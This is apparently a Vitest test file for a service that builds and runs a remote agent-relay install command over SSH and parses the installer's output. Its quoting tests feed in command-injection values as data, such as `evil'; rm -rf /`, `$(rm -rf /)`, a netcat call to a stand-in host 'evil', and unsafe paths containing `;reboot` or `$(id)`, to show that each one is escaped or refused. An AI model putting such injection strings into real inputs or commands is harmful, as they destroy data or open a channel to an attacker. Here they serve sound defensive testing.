import { describe, expect, it } from "vitest";
import {
  buildInstallCommand,
  classifyInstallExit,
  extractEmittedToken,
  parseInstallOutput,
  INSTALL_SCRIPT_URL,
  INSTALLER_FETCH_FAILED_EXIT_CODE,
} from "../src/services/install-relay.js";

// The fixed script every command carries: download to a temp file (exit 97
// when that fails), then run it as root. `removeStep` is empty unless the
// caller asked for a removal.
const scriptFor = (removeStep = "") =>
  `set -euo pipefail; f=$(mktemp); trap 'rm -f "$f"' EXIT; ` +
  `curl -fsSL ${INSTALL_SCRIPT_URL} -o "$f" || exit 97; ` +
  `${removeStep}sudo -E bash "$f" </dev/null || ` +
  `{ rc=$?; [ "$rc" -ne 97 ] || rc=1; exit "$rc"; }`;
// The script reaches the remote shell as one single-quoted word.
const quoted = (script: string) => `'${script.replace(/'/g, `'"'"'`)}'`;

describe("buildInstallCommand", () => {
  it("produces a bare bash -c invocation when no env vars are set", () => {
    const cmd = buildInstallCommand({});
    expect(cmd).toBe(`bash -c ${quoted(scriptFor())}`);
  });

  it("prefixes single-quoted env assignments when values are given", () => {
    const cmd = buildInstallCommand({
      relayDomain: "relay.example.com",
      traefikEmail: "ops@example.com",
      appsDir: "/root/git",
    });
    expect(cmd).toBe(
      `env RELAY_DOMAIN='relay.example.com' TRAEFIK_EMAIL='ops@example.com' APPS_DIR='/root/git' ` +
        `bash -c ${quoted(scriptFor())}`,
    );
  });

  it("only includes env vars that were supplied", () => {
    const cmd = buildInstallCommand({ appsDir: "/opt/apps" });
    expect(cmd).toContain(`env APPS_DIR='/opt/apps' bash -c`);
    expect(cmd).not.toContain("RELAY_DOMAIN");
    expect(cmd).not.toContain("TRAEFIK_EMAIL");
  });

  it("single-quote-escapes an apostrophe in the value so it cannot break out", () => {
    // Standard POSIX trick: close the quote, emit a literal '\'', reopen.
    const cmd = buildInstallCommand({ relayDomain: `evil'; rm -rf /` });
    expect(cmd).toContain(`RELAY_DOMAIN='evil'"'"'; rm -rf /'`);
    // Proof: the whole command still has exactly one `bash -c '…'`
    // quoted region AFTER the env prefix, meaning the apostrophe
    // injection stays inside the env-value quoting.
    expect(cmd.endsWith(`bash -c ${quoted(scriptFor())}`)).toBe(true);
  });

  it("accepts shell metacharacters in values without escaping them at the metachar level", () => {
    // Dollars, semicolons, backticks, pipes — all survive because we
    // use single-quote shell-quoting which is literal. The ONLY char
    // that needs special handling is the single quote itself, which
    // the prior test covers.
    const cmd = buildInstallCommand({
      relayDomain: "relay.ex.com; $(rm -rf /)",
      traefikEmail: "a@b.c | nc evil 1337",
    });
    expect(cmd).toContain(`RELAY_DOMAIN='relay.ex.com; $(rm -rf /)'`);
    expect(cmd).toContain(`TRAEFIK_EMAIL='a@b.c | nc evil 1337'`);
  });

  it("pins the installer URL to a hardcoded release tag (not caller-configurable, never a branch)", () => {
    // Regression guard: if someone ever adds a request-body field for
    // the script URL, this constant check flips red. Redirecting the
    // install to a lookalike script is the most dangerous shape of
    // this feature and must never become a runtime input. The URL names
    // a release tag through `refs/tags/`, so a push to a branch cannot
    // change what runs as root on the VPS.
    // The tag itself is deliberately not pinned here: a Renovate bump edits
    // only the constant, so the shape is what this test guards.
    expect(INSTALL_SCRIPT_URL).toMatch(
      /^https:\/\/raw\.githubusercontent\.com\/LanNguyenSi\/agent-relay\/refs\/tags\/v\d+\.\d+\.\d+\/install\.sh$/,
    );
    const cmd = buildInstallCommand({});
    expect(cmd).toContain(INSTALL_SCRIPT_URL);
  });

  it("fails closed: set -e and curl -f keep a 404 or a network error from reaching the root shell", () => {
    const cmd = buildInstallCommand({});
    expect(cmd).toContain("set -euo pipefail;");
    // -f: an HTTP error status is a curl failure, not a body to execute.
    expect(cmd).toMatch(/curl -[a-zA-Z]*f[a-zA-Z]* /);
    // Nothing is piped into the root shell.
    expect(cmd).not.toContain("| sudo");
    // set -e must be in force before the download, and the download must
    // end the script before the root shell is reached.
    expect(cmd.indexOf("set -euo pipefail")).toBeLessThan(cmd.indexOf("curl"));
    expect(cmd.indexOf("curl")).toBeLessThan(cmd.indexOf("sudo -E bash"));
    expect(cmd).toContain(`-o "$f" || exit ${INSTALLER_FETCH_FAILED_EXIT_CODE};`);
  });

  it("uses exit code 97 for a failed download", () => {
    expect(INSTALLER_FETCH_FAILED_EXIT_CODE).toBe(97);
  });

  it("downloads to a temp file that is removed when the command exits, then runs that file as root", () => {
    const cmd = buildInstallCommand({});
    expect(cmd).toContain(`f=$(mktemp); trap 'rm -f "$f"' EXIT;`.replace(/'/g, `'"'"'`));
    expect(cmd.endsWith(`sudo -E bash "$f" </dev/null || { rc=$?; [ "$rc" -ne 97 ] || rc=1; exit "$rc"; }'`)).toBe(true);
  });

  it("runs the installer with stdin from /dev/null and never lets it exit 97", () => {
    const cmd = buildInstallCommand({});
    // The installer must not read the ssh channel's stdin.
    expect(cmd).toContain(`sudo -E bash "$f" </dev/null`);
    // Only the download step may end the command with 97: an installer
    // exit of 97 is rewritten to 1 (all other codes pass through).
    expect(cmd).toContain(`rc=$?; [ "$rc" -ne 97 ] || rc=1; exit "$rc";`);
    expect(cmd.indexOf('sudo -E bash "$f"')).toBeLessThan(cmd.indexOf("rc=$?"));
    // The only literal 97 outside the rewrite is the download's own exit.
    expect(cmd.match(/exit 97/g)).toHaveLength(1);
  });

  it("adds no removal step unless asked", () => {
    expect(buildInstallCommand({})).not.toContain("rm -f /");
    expect(buildInstallCommand({}, {})).not.toContain("sudo rm");
  });

  it("puts the requested removal after the download and before the installer runs", () => {
    const cmd = buildInstallCommand({}, { removeBeforeRun: "/opt/agent-relay/.env" });
    expect(cmd).toBe(`bash -c ${quoted(scriptFor("sudo rm -f /opt/agent-relay/.env; "))}`);
    const fetchAt = cmd.indexOf("curl -fsSL");
    const removeAt = cmd.indexOf("sudo rm -f /opt/agent-relay/.env");
    const runAt = cmd.indexOf('sudo -E bash "$f"');
    expect(fetchAt).toBeGreaterThan(-1);
    expect(removeAt).toBeGreaterThan(fetchAt);
    expect(runAt).toBeGreaterThan(removeAt);
  });

  it("refuses a removal path that is not a plain absolute path", () => {
    for (const bad of ["relative/.env", "/opt/a b/.env", "/opt/x;reboot/.env", "/opt/../etc/.env", "/opt/$(id)/.env", "/opt/a'b/.env"]) {
      expect(() => buildInstallCommand({}, { removeBeforeRun: bad })).toThrow(/unsafe path/);
    }
  });

  it("emits the v0.2.0 env vars when they are supplied", () => {
    const cmd = buildInstallCommand({
      relayMode: "existing-traefik",
      traefikNetwork: "my-edge",
      traefikCertResolver: "myresolver",
      relayBind: "0.0.0.0",
    });
    expect(cmd).toContain(`RELAY_MODE='existing-traefik'`);
    expect(cmd).toContain(`TRAEFIK_NETWORK='my-edge'`);
    expect(cmd).toContain(`TRAEFIK_CERTRESOLVER='myresolver'`);
    expect(cmd).toContain(`RELAY_BIND='0.0.0.0'`);
  });

  it("shell-escapes shell metachars in the new v0.2.0 env values too", () => {
    // Same single-quote-escape trick the original env vars use. A hostile
    // TRAEFIK_NETWORK value can't break out of its quoting into the
    // bash -c command body.
    const cmd = buildInstallCommand({ traefikNetwork: `evil'; rm -rf /` });
    expect(cmd).toContain(`TRAEFIK_NETWORK='evil'"'"'; rm -rf /'`);
  });
});

describe("parseInstallOutput", () => {
  /**
   * Fixture pinned against the actual install.sh connection-info block
   * (agent-relay/install.sh, Step 7 on v0.2.0 — previously "Step 4:
   * Print connection info" on v0.1.x). Copy-paste with the colored
   * ANSI escapes preserved.
   *
   * If install.sh reworks its output, this test fails loudly before
   * the silent token-not-found error reaches a user's wizard.
   */
  const FIXTURE_DOMAIN_MODE =
    "\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\x1b[32m agent-relay is ready!\x1b[0m\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\n" +
    "  URL:   \x1b[36mhttps://relay.example.com\x1b[0m\n" +
    "  Token: \x1b[33mabc123deadbeef\x1b[0m\n" +
    "\n" +
    "  Health:    curl -s $URL/health\n" +
    "  API:       curl -s -H 'Authorization: Bearer $TOKEN' $URL/api/apps\n" +
    "  MCP:       $URL/mcp\n" +
    "\n" +
    "  Apps dir:  /root/git\n" +
    "  Config:    /opt/agent-relay/.env\n" +
    "\n" +
    "  \x1b[36mAdd to deploy-panel:\x1b[0m\n" +
    "    Name:       vps-01\n" +
    "    Host:       192.168.1.100\n" +
    "    Relay URL:  https://relay.example.com\n" +
    "    Relay Token: abc123deadbeef\n";

  const FIXTURE_PORT_MODE =
    "\n" +
    "  URL:   \x1b[36mhttp://192.168.1.100:8222\x1b[0m\n" +
    "  Token: \x1b[33mdeadbeefcafe\x1b[0m\n" +
    "\n";

  it("extracts URL + Token from the domain-mode installer output", () => {
    const r = parseInstallOutput(FIXTURE_DOMAIN_MODE);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayUrl).toBe("https://relay.example.com");
      expect(r.value.relayToken).toBe("abc123deadbeef");
    }
  });

  it("extracts URL + Token from the port-only (no domain) installer output", () => {
    const r = parseInstallOutput(FIXTURE_PORT_MODE);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayUrl).toBe("http://192.168.1.100:8222");
      expect(r.value.relayToken).toBe("deadbeefcafe");
    }
  });

  it("returns url_not_found when there is no URL: line", () => {
    const r = parseInstallOutput("some output without the keyword\nToken: abc\n");
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.error.kind).toBe("url_not_found");
  });

  it("returns token_not_found when URL: is present but Token: is absent", () => {
    const r = parseInstallOutput("  URL: https://relay.example.com\n(no token)\n");
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.error.kind).toBe("token_not_found");
  });

  it("does not mis-match the `Relay URL:` / `Relay Token:` labels", () => {
    // These appear in the second "Add to deploy-panel" block. If the
    // first block ever goes missing, we want token_not_found — NOT a
    // silent match on the secondary block that might drift. This test
    // pins the one-source-of-truth behaviour.
    const outputWithOnlySecondaryBlock =
      "\n  Add to deploy-panel:\n" +
      "    Name:       vps\n" +
      "    Relay URL:  https://relay.example.com\n" +
      "    Relay Token: abc\n";
    const r = parseInstallOutput(outputWithOnlySecondaryBlock);
    expect(r.ok).toBe(false);
    if (!r.ok) expect(r.error.kind).toBe("url_not_found");
  });

  it("tolerates tab indentation", () => {
    const r = parseInstallOutput("\tURL: https://x\n\tToken: y\n");
    expect(r.ok).toBe(true);
  });

  it("captures the Mode line from install.sh v0.2.0 output", () => {
    // agent-relay v0.2.0 prints a `  Mode:  <mode>` info line above
    // the URL/Token block. We capture it for UI display; parseInstallOutput
    // still succeeds without it (v0.1.x back-compat).
    const fixture =
      "\n  Mode:  \x1b[36mexisting-traefik\x1b[0m\n" +
      "  URL:   \x1b[36mhttps://relay.example.com\x1b[0m\n" +
      "  Token: \x1b[33mtok\x1b[0m\n";
    const r = parseInstallOutput(fixture);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayMode).toBe("existing-traefik");
      expect(r.value.relayUrl).toBe("https://relay.example.com");
    }
  });

  it("leaves relayMode undefined for v0.1.x output (no Mode line)", () => {
    // Back-compat: operators running install.sh v0.1.x should still
    // succeed — parseInstallOutput returns { relayMode: undefined }.
    const r = parseInstallOutput(FIXTURE_DOMAIN_MODE);
    expect(r.ok).toBe(true);
    if (r.ok) expect(r.value.relayMode).toBeUndefined();
  });

  it("ignores a Mode line with an unknown value instead of crashing", () => {
    // Defensive: a typoed / unexpected mode value should not block the
    // parse — URL/Token are the critical path, Mode is advisory.
    const fixture =
      "  Mode:  bogus\n  URL:   https://x\n  Token: y\n";
    const r = parseInstallOutput(fixture);
    expect(r.ok).toBe(true);
    if (r.ok) expect(r.value.relayMode).toBeUndefined();
  });

  // ── Full-block v0.2.0 fixtures ─────────────────────────────────────────
  //
  // The above tests use minimal fixtures focused on the `URL:` / `Token:`
  // / `Mode:` lines. The below fixtures replicate install.sh v0.2.0's
  // complete Step-7 output block byte-for-byte, including the trailing
  // info + "Add to deploy-panel" sections and all ANSI color sequences.
  // They exist as a regression guard: if install.sh reworks its output
  // layout (line breaks, ANSI wrapping, label spacing), these fail
  // before the silent token_not_found error hits a real wizard run.
  //
  // Kept separate from the minimal-fixture tests so a drift between
  // "quick-sanity URL/Token lines" and "actual Step-7 block shape" is
  // immediately visible.

  const FIXTURE_GREENFIELD_V2 =
    "\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\x1b[32m agent-relay is ready!\x1b[0m\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\n" +
    "  Mode:  \x1b[36mgreenfield\x1b[0m\n" +
    "  URL:   \x1b[36mhttps://relay.example.com\x1b[0m\n" +
    "  Token: \x1b[33mgreenfield-token-abc123\x1b[0m\n" +
    "\n" +
    "  Health:    curl -s $URL/health\n" +
    "  API:       curl -s -H 'Authorization: Bearer $TOKEN' $URL/api/apps\n" +
    "  MCP:       $URL/mcp\n" +
    "\n" +
    "  Apps dir:  /home/deploy/apps\n" +
    "  Config:    /opt/agent-relay/.env\n" +
    "\n" +
    "  \x1b[36mAdd to deploy-panel:\x1b[0m\n" +
    "    Name:       vps-greenfield\n" +
    "    Host:       192.168.1.100\n" +
    "    Relay URL:  https://relay.example.com\n" +
    "    Relay Token: greenfield-token-abc123\n";

  const FIXTURE_EXISTING_TRAEFIK_V2 =
    "\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\x1b[32m agent-relay is ready!\x1b[0m\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\n" +
    "  Mode:  \x1b[36mexisting-traefik\x1b[0m\n" +
    "  URL:   \x1b[36mhttps://relay.example.com\x1b[0m\n" +
    "  Token: \x1b[33mexisting-traefik-tok-xyz\x1b[0m\n" +
    "\n" +
    "  Health:    curl -s $URL/health\n" +
    "  API:       curl -s -H 'Authorization: Bearer $TOKEN' $URL/api/apps\n" +
    "  MCP:       $URL/mcp\n" +
    "\n" +
    "  Apps dir:  /root/git\n" +
    "  Config:    /opt/agent-relay/.env\n" +
    "\n" +
    "  \x1b[36mAdd to deploy-panel:\x1b[0m\n" +
    "    Name:       vps-with-traefik\n" +
    "    Host:       10.0.0.5\n" +
    "    Relay URL:  https://relay.example.com\n" +
    "    Relay Token: existing-traefik-tok-xyz\n";

  const FIXTURE_PORT_ONLY_V2_PUBLIC =
    "\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\x1b[32m agent-relay is ready!\x1b[0m\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\n" +
    "  Mode:  \x1b[36mport-only\x1b[0m\n" +
    "  URL:   \x1b[36mhttp://147.93.126.206:8222\x1b[0m\n" +
    "  Token: \x1b[33mport-only-pub-tok-999\x1b[0m\n" +
    "\n" +
    "  \x1b[33mPort-only mode: no TLS.\x1b[0m\n" +
    "  Bind: 0.0.0.0:8222.\n" +
    "  If this host is reachable from the internet, ensure a firewall or\n" +
    "  reverse proxy handles TLS termination for :8222.\n" +
    "\n" +
    "  Health:    curl -s $URL/health\n" +
    "  API:       curl -s -H 'Authorization: Bearer $TOKEN' $URL/api/apps\n" +
    "  MCP:       $URL/mcp\n" +
    "\n" +
    "  Apps dir:  /home/deploy/apps\n" +
    "  Config:    /opt/agent-relay/.env\n" +
    "\n" +
    "  \x1b[36mAdd to deploy-panel:\x1b[0m\n" +
    "    Name:       vps-portonly\n" +
    "    Host:       147.93.126.206\n" +
    "    Relay URL:  http://147.93.126.206:8222\n" +
    "    Relay Token: port-only-pub-tok-999\n";

  const FIXTURE_PORT_ONLY_V2_LOOPBACK =
    "\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\x1b[32m agent-relay is ready!\x1b[0m\n" +
    "\x1b[36m════════════════════════════════════════════════════════════\x1b[0m\n" +
    "\n" +
    "  Mode:  \x1b[36mport-only\x1b[0m\n" +
    "  URL:   \x1b[36mhttp://147.93.126.206:8222\x1b[0m\n" +
    "  Token: \x1b[33mport-only-loop-tok-111\x1b[0m\n" +
    "\n" +
    "  \x1b[33mPort-only mode: no TLS.\x1b[0m\n" +
    "  Bind: 127.0.0.1:8222.\n" +
    "  \x1b[33mLoopback bind:\x1b[0m the URL above is NOT reachable from outside this host.\n" +
    "  Front it with a local reverse proxy, or re-run with RELAY_BIND=0.0.0.0\n" +
    "  if deploy-panel should reach it directly.\n" +
    "\n" +
    "  Health:    curl -s $URL/health\n" +
    "  API:       curl -s -H 'Authorization: Bearer $TOKEN' $URL/api/apps\n" +
    "  MCP:       $URL/mcp\n" +
    "\n" +
    "  Apps dir:  /home/deploy/apps\n" +
    "  Config:    /opt/agent-relay/.env\n" +
    "\n" +
    "  \x1b[36mAdd to deploy-panel:\x1b[0m\n" +
    "    Name:       vps-loopback\n" +
    "    Host:       147.93.126.206\n" +
    "    Relay URL:  http://147.93.126.206:8222\n" +
    "    Relay Token: port-only-loop-tok-111\n";

  it("parses the full v0.2.0 greenfield block end-to-end", () => {
    const r = parseInstallOutput(FIXTURE_GREENFIELD_V2);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayMode).toBe("greenfield");
      expect(r.value.relayUrl).toBe("https://relay.example.com");
      expect(r.value.relayToken).toBe("greenfield-token-abc123");
    }
  });

  it("parses the full v0.2.0 existing-traefik block end-to-end", () => {
    const r = parseInstallOutput(FIXTURE_EXISTING_TRAEFIK_V2);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayMode).toBe("existing-traefik");
      expect(r.value.relayUrl).toBe("https://relay.example.com");
      expect(r.value.relayToken).toBe("existing-traefik-tok-xyz");
    }
  });

  it("parses the full v0.2.0 port-only block with public bind (0.0.0.0)", () => {
    // The public-bind variant carries the "If this host is reachable from
    // the internet..." warning text, which contains `:8222.` — confirm
    // the URL regex doesn't greedily grab that period-terminated fragment
    // instead of the real URL.
    const r = parseInstallOutput(FIXTURE_PORT_ONLY_V2_PUBLIC);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayMode).toBe("port-only");
      expect(r.value.relayUrl).toBe("http://147.93.126.206:8222");
      expect(r.value.relayToken).toBe("port-only-pub-tok-999");
    }
  });

  it("parses the full v0.2.0 port-only block with loopback bind (127.0.0.1)", () => {
    // The loopback variant adds a second ANSI block ("Loopback bind:")
    // between the URL line and the info section. The URL is still the
    // external host IP, NOT 127.0.0.1 — the loopback text is advisory
    // only, matching the B2 fix in install.sh.
    const r = parseInstallOutput(FIXTURE_PORT_ONLY_V2_LOOPBACK);
    expect(r.ok).toBe(true);
    if (r.ok) {
      expect(r.value.relayMode).toBe("port-only");
      expect(r.value.relayUrl).toBe("http://147.93.126.206:8222");
      expect(r.value.relayToken).toBe("port-only-loop-tok-111");
    }
  });
});

describe("classifyInstallExit", () => {
  it("returns null for exit 0 (the caller parses the output)", () => {
    expect(classifyInstallExit(0)).toBeNull();
    expect(classifyInstallExit(0, "curl: (22) The requested URL returned error: 404")).toBeNull();
  });

  it("maps exit 97 to installer_fetch_failed and carries curl's line", () => {
    expect(classifyInstallExit(97, "curl: (22) The requested URL returned error: 404")).toEqual({
      kind: "installer_fetch_failed",
      message: "could not download the installer: curl: (22) The requested URL returned error: 404",
    });
  });

  it("maps exit 97 without a stderr line to installer_fetch_failed with a plain message", () => {
    expect(classifyInstallExit(97)).toEqual({
      kind: "installer_fetch_failed",
      message: "could not download the installer",
    });
    expect(classifyInstallExit(97, "   ")?.message).toBe("could not download the installer");
  });

  it("carries the stderr line into the installer_failed message", () => {
    expect(classifyInstallExit(1, "some line")).toEqual({
      kind: "installer_failed",
      message: "the installer exited with code 1: some line",
    });
    expect(classifyInstallExit(5, "")?.message).toBe("the installer exited with code 5");
  });

  it("maps any other non-zero exit, including -1, to installer_failed with the code", () => {
    expect(classifyInstallExit(1)).toEqual({
      kind: "installer_failed",
      message: "the installer exited with code 1",
    });
    expect(classifyInstallExit(96)?.kind).toBe("installer_failed");
    expect(classifyInstallExit(98)?.kind).toBe("installer_failed");
    expect(classifyInstallExit(-1)).toEqual({
      kind: "installer_failed",
      message: "the installer exited with code -1",
    });
  });

  it("sanitises the stderr line: escapes and control characters out, length bounded", () => {
    const dirty = "\x1b[31mcurl: (6) Could not resolve host\x1b[0m\r\x07\ttail\x7fend";
    const res = classifyInstallExit(97, dirty);
    expect(res?.message).toBe("could not download the installer: curl: (6) Could not resolve host   tail end");
    expect(res?.message).not.toContain("\x7f");
    // The cap is exactly 200 characters of the line plus an ellipsis.
    const prefix = "could not download the installer: ";
    expect(classifyInstallExit(97, "x".repeat(5000))?.message).toBe(`${prefix}${"x".repeat(200)}…`);
    // A line of exactly 200 characters is kept whole, 201 is cut.
    expect(classifyInstallExit(97, "y".repeat(200))?.message).toBe(`${prefix}${"y".repeat(200)}`);
    expect(classifyInstallExit(97, "z".repeat(201))?.message).toBe(`${prefix}${"z".repeat(200)}…`);
  });
});

// A route test cannot hand the route an unterminated line (the SSH executor
// only forwards complete lines), so the "cut-off token is never returned"
// contract is pinned here, as one table.
describe("extractEmittedToken", () => {
  it.each([
    { name: "complete block", out: "\n  Mode:  greenfield\n  URL:   https://r.example\n  Token: abc123\n", token: "abc123" },
    { name: "token line only, no URL", out: "  Token: abc123\n", token: "abc123" },
    { name: "ANSI around the token", out: "  Token: \x1b[33mabc123\x1b[0m\n", token: "abc123" },
    { name: "CRLF line end", out: "  Token: abc123\r\n", token: "abc123" },
    { name: "trailing blanks before the break", out: "  Token: abc123  \n", token: "abc123" },
    { name: "token cut off at the end of the output", out: "  URL: https://r.example\n  Token: abc1", token: null },
    { name: "label without a value", out: "  Token:\n", token: null },
    { name: "restated block label is not matched", out: "  Relay Token: abc123\n", token: null },
    { name: "empty output", out: "", token: null },
    { name: "empty label, a one-word line follows", out: "  Token:\nword\n", token: null },
    { name: "blank-only label, a one-word line follows", out: "  Token: \n  word\n", token: null },
    { name: "text after the token on its line", out: "  Token: abc more\n", token: null },
  ])("$name", ({ out, token }) => {
    expect(extractEmittedToken(out)).toBe(token);
  });

  // Both read one token line, so one output never yields two different
  // tokens. `parsed` is null when parseInstallOutput reports an error; the
  // parser alone accepts a last line that ends the output without a break.
  const URL_LINE = "  URL: https://r.example\n";
  it.each([
    { name: "complete block", out: `${URL_LINE}  Token: tok-1.2_3\n`, parsed: "tok-1.2_3", emitted: "tok-1.2_3" },
    { name: "text after the token", out: `${URL_LINE}  Token: abc more\n`, parsed: null, emitted: null },
    {
      name: "text after the token, a later line has the real one",
      out: `${URL_LINE}  Token: (generating now)\n  Token: real\n`,
      parsed: "real",
      emitted: "real",
    },
    { name: "empty label, a one-word line follows", out: `${URL_LINE}  Token:\nword\n`, parsed: null, emitted: null },
    { name: "last line without a line break", out: `${URL_LINE}  Token: abc1`, parsed: "abc1", emitted: null },
  ])("agrees with parseInstallOutput: $name", ({ out, parsed, emitted }) => {
    const result = parseInstallOutput(out);
    expect(result.ok ? result.value.relayToken : null).toBe(parsed);
    expect(extractEmittedToken(out)).toBe(emitted);
  });
});
